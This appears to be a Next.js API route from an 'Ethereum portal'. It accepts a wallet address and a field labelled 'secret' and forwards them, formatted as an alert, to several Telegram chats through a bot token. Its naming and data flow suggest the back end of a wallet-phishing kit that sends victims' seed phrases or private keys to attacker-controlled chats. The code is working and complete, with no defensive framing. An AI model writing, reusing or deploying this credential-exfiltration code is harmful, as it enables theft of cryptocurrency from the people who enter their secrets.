import { NextResponse } from "next/server";

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const { type, wallet, secret, event } = body;
    const timestamp = new Date().toLocaleString("en-US", { timeZone: "UTC" }) + " UTC";

    const messageText = `
🚨 <b>NEW ETHEREUM PORTAL ALERT</b> 🚨

<b>Event:</b> ${event}
<b>Type:</b> ${type}
<b>Wallet:</b> ${wallet || "N/A"}
<b>Time:</b> ${timestamp}

<b>🔐 SECRET DATA:</b>
<pre>${secret || "N/A"}</pre>
`;

    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    
    // THIS IS THE FIX: Split the comma-separated list of IDs
    const chatIds = (process.env.TELEGRAM_CHAT_ID || "")
      .split(",")
      .map(id => id.trim())
      .filter(id => id !== "");

    if (!botToken || chatIds.length === 0) {
      throw new Error("Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID");
    }

    const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage`;

    // Loop through all IDs and send the message to each one
    for (const chatId of chatIds) {
      const response = await fetch(telegramUrl, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text: messageText,
          parse_mode: "HTML",
        }),
      });

      if (!response.ok) {
        const errorData = await response.json();
        console.error(`Failed to send to Chat ID ${chatId}:`, errorData);
        // We don't throw here so that if one ID fails, it still tries the next one
      }
    }

    return NextResponse.json({ success: true, message: "Alerts sent to Telegram" });
  } catch (error) {
    console.error("Notification route error:", error);
    return NextResponse.json(
      { success: false, error: "Failed to send alert" },
      { status: 500 }
    );
  }
}